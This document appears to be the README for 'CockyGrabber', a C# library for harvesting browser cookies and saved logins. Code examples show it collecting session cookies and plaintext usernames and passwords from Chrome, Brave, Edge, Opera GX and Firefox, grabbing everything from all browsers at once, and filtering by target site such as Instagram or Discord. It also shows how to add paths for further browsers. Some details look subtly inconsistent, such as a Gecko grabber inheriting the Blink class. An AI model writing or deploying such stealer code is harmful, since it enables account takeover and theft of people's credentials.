## Importing CockyGrabber

```cs
using CockyGrabber;
using CockyGrabber.Grabbers;
```

## Grabbing Cookies

### Grabbing Cookies from Chromium/Blink-based Browsers

Grabbing Chrome cookies using the `ChromeGrabber`:

```cs
ChromeGrabber grabber = new ChromeGrabber(); // Create Grabber
var cookies = grabber.GetCookies(); // Collect all Cookies with GetCookies()

// Print the Hostname, Name, and Value of every cookie:
foreach(Blink.Cookie cookie in cookies) // Chrome is Blink based so it uses Blink.Cookie
{
    string cookieHostname = cookie.HostKey;
    string cookieName = cookie.Name;
    string cookieValue = cookie.EncryptedValue;
    Console.WriteLine($"{cookieHostname}: {cookieName} = {cookieValue}");
}
```

*To collect the Cookies of any other Chromium/Blink-based browser just replace `ChromeGrabber` with `OperaGxGrabber`, `BraveGrabber`, or `EdgeGrabber`, and so on...*

### Grabbing Cookies from Gecko-based Browsers

Here is an example with the `FirefoxGrabber`:

```cs
FirefoxGrabber grabber = new FirefoxGrabber(); // Create Grabber
var cookies = grabber.GetCookies(); // Collect all Cookies with GetCookies()

// Print Hostname, Name, and Value of every cookie:
foreach(Gecko.Cookie cookie in cookies) // Firefox is Gecko-based so it uses Gecko.Cookie
{
    string cookieHostname = cookie.Host;
    string cookieName = cookie.Name;
    string cookieValue = cookie.Value;
    Console.WriteLine($"{cookieHostname}: {cookieName} = {cookieValue}");
}
```

## Grabbing Logins

### Grabbing Logins from Chromium/Blink-based Browsers

Example using `BraveGrabber`:

```cs
BraveGrabber grabber = new BraveGrabber(); // Create Grabber
var logins = grabber.GetLogins(); // Collect all Logins with GetLogins()

// Print the Origin(URL), Username value and Password value of every Login:
foreach(Blink.Login login in logins) // Brave is Blink based so it uses Blink.Login
{
    string loginUrl = login.OriginUrl;
    string loginUsername = login.UsernameValue;
    string loginPassword = login.PasswordValue;
    Console.WriteLine($"{loginUrl}: {loginUsername} = {loginPassword}");
}
```

*Same thing goes here if you want to collect OperaGx, Chrome or Edge Cookies just replace `BraveGrabber` with `OperaGxGrabber`, `EdgeGrabber`, ...*

### Grabbing Logins from Gecko-based Browsers

```cs
FirefoxGrabber grabber = new FirefoxGrabber();
var logins = grabber.GetLogins();

foreach(Firefox.Login login in logins)
// ...
```

## Grabbing data from multiple Browsers

CockyGrabber provides a `UniversalGrabber` which can be used to grab Cookies, Logins, and such from multiple Browsers.</br>
Here is an example showing how to grab stuff from all Chromium/Blink-browsers:

```cs
UniversalGrabber grabber = new UniversalGrabber(); // Create Grabber

var cookies = grabber.GetAllBlinkCookies(); // Collect the Cookies from all Chromium/Blink based browsers
var logins = grabber.GetAllBlinkLogins(); // Collect the Logins from all Chromium/Blink based browsers
```

and here is how to get **EVERYTHING**:

```cs
UniversalGrabber grabber = new UniversalGrabber(); // Create Grabber

var all_cookies = grabber.GetAllCookies(); // Collect Cookies from ALL browsers
var blink_cookies = all_cookies.Item1; // Simplify the grabbed Chromium/Blink Cookies
var gecko_cookies = all_cookies.Item2; // Simplify the grabbed Gecko Cookies

var all_logins = grabber.GetAllLogins(); // Collect Logins from ALL browsers
var blink_logins = all_logins.Item1; // Simplify the grabbed Chromium/Blink Logins
var gecko_logins = all_logins.Item2; // Simplify the grabbed Gecko Logins
```

## Getting specific data by Headers

Say you want to grab the cookies or logins of a specific hostname/website; how would you do it?
You use the *"Get-By Methods"* like `GetCookiesBy()` or `GetLoginsBy()`!

Here is an example with the `EdgeGrabber`:

```cs
EdgeGrabber grabber = new EdgeGrabber(); // Create Grabber

// Collect all Instagram Cookies:
var instagram_cookies = grabber.GetCookiesBy(Chromium.CookieHeader.host_key, ".instagram.com");

// Collect all Discord Logins:
var discord_logins = grabber.GetLoginsBy(Chromium.LoginHeader.origin_url, "https://discord.com/login");

// Collect the Logins that have the same password as you specified:
var logins_by_pswd = grabber.GetLoginsBy(Chromium.LoginHeader.password_value, "password123");
```

> *(A documentation for the Item Headers such as `Blink.LoginHeader` and `Gecko.LoginHeader` will come in near future)*

## Catching Exceptions

CockyGrabber also gives you the option to catch unexpected occurrences like errors:

```cs
try
{
    // Grab them Cookies and Logins:
    var c = grabber.GetCookies();
    var l = grabber.GetLogins();
}
catch (GrabberException e)
{
    // Check Error:
    switch (e.Error)
    {
        case GrabberError.CookiesNotFound: // Cookies weren't found
            Console.WriteLine("ERROR! The Cookie DB couldn't be found!");
            break;
        case GrabberError.LoginsNotFound: // Logins weren't found
            Console.WriteLine("ERROR! The Login DB couldn't be found!");
            break;
        case GrabberError.LocalStateNotFound: // Key wasn't found
            Console.WriteLine("ERROR! The 'Local State' file couldn't be found!");
            break;
    }
    Console.WriteLine("Original Exception: " + e);
}
```

## Adding Custom Browsers

If you want to add support for a new browser, you can do it by adding a new grabber class that inherits from `BlinkGrabber` or `GeckoGrabber`. After crating the class you will need to specify the browser's paths to the databases and files.

### CustomBlinkGrabber Example

```cs
public class CustomBlinkGrabber : BlinkGrabber
{
    public override string CookiePath
    {
        get
        {
            // This is the path to the Cookie Database
            return $"C:\\Users\\{Environment.UserName}\\AppData\\Local\\CustomBrowser\\Default\\Cookies";
        }
    }
    public override string LocalStatePath
    {
        get
        {
            // This is the path to the 'Local State' file of the browser
            return $"C:\\Users\\{Environment.UserName}\\AppData\\Local\\CustomBrowser\\Local State";
        }
    }
    public override string LoginDataPath
    {
        get
        {
            // This is the path to the Login Database
            return $"C:\\Users\\{Environment.UserName}\\AppData\\Local\\CustomBrowser\\Default\\Login Data";
        }
    }
}
```

### CustomGeckoGrabber Example

```cs
public class CustomGeckoGrabber : BlinkGrabber
{
    public override string ProfilesPath
    {
        get
        {
            // This is the path to the Profiles folder of the browser
            return $"C:\\Users\\{Environment.UserName}\\AppData\\Local\\CustomBrowser\\Profiles";
        }
    }
}
```
